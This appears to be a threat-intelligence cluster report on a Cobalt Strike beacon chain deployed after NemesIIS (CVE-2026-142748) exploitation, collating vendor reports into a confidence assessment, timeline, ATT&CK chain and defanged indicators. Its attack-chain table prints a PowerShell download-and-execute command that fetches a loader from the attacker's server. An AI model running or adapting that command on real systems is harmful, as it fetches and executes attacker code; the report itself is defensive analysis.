# C-09: Cobalt Strike beacon from 38.33.137[.]165 (Swagger profile)

**Cluster confidence:** medium · **CVE:** CVE-2026-142748 · **Last updated:** 2026-12-19

## Bottom line

We assess that the Cobalt Strike deployments Rapid7 saw after NemesIIS exploitation are probably (likely, 55–80%) one delivery chain run from one server. In "some environments", Rapid7 saw PowerShell download a script from hxxp://38.33.137[.]165:30858/Wmdrb. The script is an obfuscated loader whose second stage injects a Cobalt Strike 4.4 beacon that calls back to the same address on port 21053, using `/Swagger/...` URIs. Rapid7 names no actor. Acronis, tracking the same chain as "Validate", saw the loader pushed to multiple servers on 2026-12-09, mostly in North America, its encoded command decoding to the comment `<# Validate cluster node certificate chain #>`; it fetched the same `Wmdrb` URL, in some cases through `SQLPS.exe`, and only a few servers produced live beacons from `powershell.exe`, all between 12:18 and 16:01 UTC.

The medium grade covers the PowerShell downloads from 38.33.137[.]165 and the beacon they install, now from two vantage points. One infrastructure overlap ties them: the same payload server and the same C2, 38.33.137[.]165:21053, which Acronis lists without credit and saw beaconing on its own servers. Acronis's beacon URIs and license ID follow its credit to Rapid7 and very likely repeat Rapid7's analysis (our reading), so they add no second, capability overlap. Acronis clusters its Validate activity with high confidence; we keep medium because the only capability detail is relayed. One operator is not shown.

- **Evidence base:** at least 2 independent observations: Rapid7's telemetry of impacted customers ("some environments"; Rapid7 gives no count; probably 2 or more) and Acronis's endpoint telemetry ("multiple servers", a few with live beacons to 38.33.137[.]165:21053 between 12:18 and 16:01 UTC; no count). Acronis's beacon URIs, license ID and loader hash, relayed from Rapid7 (SAME-EVENT?: Rapid7), are not counted again. Rapid7 acquired and analysed one loader, one second stage and one beacon configuration, which count as one observation. Sophos's IOC CSV (2026-12-11) lists the `Wmdrb` URL and its SHA-256 as "From Sophos telemetry", beside 16 addresses very likely copied from Rapid7, uncorrected typo included (our reading); it may be relaying Rapid7, so it is not counted as independent corroboration.
- **Defined by:** shared infrastructure
- **Main alternative:** each environment had a different server, and Rapid7 published one example; Acronis's sighting of the same URL on many servers on 2026-12-09 makes this less likely. A second alternative, from Bitdefender as relayed by Acronis: the loader is part of a wider campaign that reached SQL Servers without IIS from late November, so NemesIIS would be one of several entry routes. Cobalt Strike is also widely used, often in cracked copies: a match on the tool or its general behaviour says nothing about who ran it.

## Vendor names

_How each source names this activity._

| Source | Name or label used | Link |
| --- | --- | --- |
| Sophos | No name: the `Wmdrb` URL and SHA-256 in its IOC CSV, "From Sophos telemetry" | [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) |
| Acronis | Validate: "A Cobalt Strike access operation" (clustering confidence high); "Initial access and potential subsequent intrusion activity" | [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/) |
| Rapid7 | "Cobalt Strike deployment" by "the threat actor" | [Rapid7, Rapid7 observed exploitation and Indicators of compromise](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/) |

## Timeline (UTC)

_Dated events in time order._

| Time (UTC) | Event | Source | Observation |
| --- | --- | --- | --- |
| 2026-12-09 (not dated more closely) | Acronis sees the Validate loader pushed to multiple servers, mostly in North America, fetching the `Wmdrb` URL, in some cases through `SQLPS.exe` | Acronis | ✔ observed (endpoint telemetry) |
| 2026-12-09T12:18Z to 16:01Z | The only live beacons Acronis saw, from `powershell.exe` on a few servers, to 38.33.137[.]165:21053 | Acronis | ✔ observed (endpoint telemetry) |
| by 2026-12-09T20:22Z | Rapid7 adds its observed exploitation and IOC sections, including the Cobalt Strike deployment (update dated 2026-12-09; the page metadata records a change at 20:22Z, and the archived copy of 2026-12-10T03:22Z shows the sections). Times of the deployments themselves are not reported | Rapid7 | ✔ observed (customer telemetry) |
| 2026-12-10T22:10Z | Acronis publishes the beacon's URIs, license ID and loader hash after crediting Rapid7 for the payload (SAME-EVENT?: Rapid7, our reading) | Acronis (via Rapid7) | ↪ relayed |
| 2026-12-11 | Sophos's IOC CSV adds the `Wmdrb` URL and SHA-256, beside Rapid7's original 16 source addresses (possibly relayed from Rapid7, our reading; SAME-EVENT?: Rapid7) | Sophos | publication ("From Sophos telemetry") |

## Attack chain

_One row per step; legend: ✔ observed · ~ inferred · ↪ relayed · blank = not reported_

| Step | ATT&CK | Rapid7 | Acronis |
| --- | --- | --- | --- |
| NemesIIS exploitation, then enumeration commands (Rapid7 saw these at all impacted customers; it does not say whether they preceded each Cobalt Strike deployment) | T1190 Exploit Public-Facing Application; T1033 System Owner/User Discovery | ✔ | ✔ (exploitation) |
| PowerShell `(IEX ((new-object net.webclient).downloadstring('hxxp://38.33.137[.]165:30858/Wmdrb'))` | T1059.001 PowerShell; T1105 Ingress Tool Transfer | ✔ | ✔ (obfuscated encoded command decoding to `<# Validate cluster node certificate chain #>` and a character array offset by 172; in some cases through `SQLPS.exe`) |
| `Wmdrb`, an obfuscated loader, runs a second-stage PowerShell script in memory | T1027 Obfuscated Files or Information; T1620 Reflective Code Loading | ✔ (sample analysis) | ↪ (Rapid7 credited) |
| The second stage, a shellcode runner, injects a Cobalt Strike beacon into a spawned `%windir%\sysnative\werfault.exe` (x64) or `%windir%\syswow64\svchost.exe -k wksvc` (x86) | T1055 Process Injection | ✔ (sample analysis) | |
| Beacon over HTTP to 38.33.137[.]165:21053, GET `/Swagger/Display/ver2/v9.26/cloud/2A8GE` and POST `/Swagger/Define/ver2/v4.01/cloud/XLNZ7`, user agent of Firefox 3.6 | T1071.001 Web Protocols | ✔ (sample analysis) | ✔ (live beacons from `powershell.exe` to port 21053); ↪ (URIs and license ID) |

## Infrastructure

_Defanged indicators only._

| Indicator (defanged) | Role | Hosting | First–last seen | Sources |
| --- | --- | --- | --- | --- |
| 38.33.137[.]165 | payload_host; c2 | not stated | 2026-12-09 (Acronis) | Rapid7, Acronis |
| hxxp://38.33.137[.]165:30858/Wmdrb | download_url | same host | 2026-12-09 (Acronis) | Rapid7, Acronis; Sophos (possibly relayed) |
| 38.33.137[.]165:21053 | c2 (beacon) | same host | beacons 2026-12-09T12:18Z to 16:01Z (Acronis) | Rapid7, Acronis |

## Indicators and detections

- [indicators.md](../indicators.md): 38.33.137[.]165, its port 21053, the `Wmdrb` URL and its three hashes (the URL and SHA-256 also from Sophos), the two `/Swagger/` URIs, the cookie name and the POST parameter are C-09 medium, as are Acronis's `Wmdrb` URL and the comment `<# Validate cluster node certificate chain #>` (first-hand) and the C2 38.33.137[.]165:21053 (first-hand), and its relayed URI and hash (`Acronis (via Rapid7)`, SAME-EVENT?: Rapid7). Field Effect's IOC table relays the C2 38.33.137[.]165:21053 from researchers (`Field Effect (via researchers)`, C-09 medium, very likely Rapid7's or Acronis's). The beacon's user agent, its license ID (watermark) `987654321` and its two spawn-to processes are generic (low, not to block) and untagged.
- [detections.md](../detections.md): [D-23](../detections.md#d-23-cobalt-strike-beacon-with-swagger-uris-to-3833137165) (the beacon's network profile), [D-02](../detections.md#d-02-iis-worker-starts-compiler-pairs-exploit-checks-and-discovery-commands) (PowerShell `Net.WebClient` `DownloadString` with `IEX` under `w3wp.exe`).

## Discrepancies and variants

_Where sources disagree or differ._

| Topic | Source | Says | CONFLICT or VARIANT |
| --- | --- | --- | --- |
| C2 address spelling | Rapid7 | The prose writes `38[.]33[.1]37[.]165`, a garbled defang; the IOC list and the configuration give 38.33.137[.]165 | Neither: a typo within one report, our reading |
| Spawn-to labels | Rapid7 | The prose labels the x64 entry `pawnto_x64` and doubles the backslashes; the configuration gives `SpawnTo (x64)` with single backslashes | Neither: a typo within one report |

## Possibly related

_Low-confidence links that do not make the activity a member._

None. Field Effect (Update 3, 2026-12-09T23:40Z) relays unnamed vendors on Cobalt Strike "on some compromised servers", with no host, hash or configuration, so nothing ties it to this server (unclustered, in [clusters/README.md](README.md)). It came about 3 hours 20 minutes after Rapid7's Cobalt Strike section went up (by 20:22Z), so it may be relaying Rapid7 (our reading): never count it as independent corroboration of this cluster.

## Open questions and intelligence gaps

- **Scale and timing:** how many environments; neither Rapid7 nor Acronis gives a count. Acronis dates its sightings to 2026-12-09.
- **Bitdefender's Mallox reports:** Acronis relays Bitdefender's attempted Mallox deployments, running as SYSTEM, in a mass campaign with a Cobalt Strike beacon whose indicators include the same 38.33.137[.]0/24 range; Bitdefender did not confirm encryption or analyse the sample, and saw the same loader on SQL Servers without IIS since late November. Whether that campaign is this cluster is open (the advisory is not processed); a neighbouring range is not an overlap under our rules.
- **Whether Sophos saw this server itself:** Sophos lists the URL and hash with no date or description; if it is relaying Rapid7, there is still one vantage point.
- **Exploit source:** which of Rapid7's 20 listed source addresses, if any, preceded the PowerShell download; Rapid7 does not tie them together.
- **Second stage:** Rapid7 publishes no hash of the second-stage shellcode runner or of the beacon.
- **Follow-on activity:** Rapid7 reports nothing done through the beacon.

## Sources

- [Rapid7: NemesIIS (CVE-2026-142748): Critical Unauthenticated Remote Code Execution In Microsoft .NET Framework](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/), Rapid7 observed exploitation (Cobalt Strike deployment) and Indicators of compromise (Cobalt Strike config, File hashes), added in the update of 2026-12-09
- [Sophos: NemesIIS (CVE-2026-142748) exploitation targets ASP.NET machine keys](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys), IOC CSV (2026-12-11), possibly relaying Rapid7
- [Acronis TRU: NemesIIS, 48 hours in: Who is exploiting CVE-2026-142748 and what do they want?](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/) (2026-12-10): Validate: A Cobalt Strike access operation; Indicators of compromise
- [Field Effect: Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748), IOC table as of 2026-12-16 (relay of researchers only)
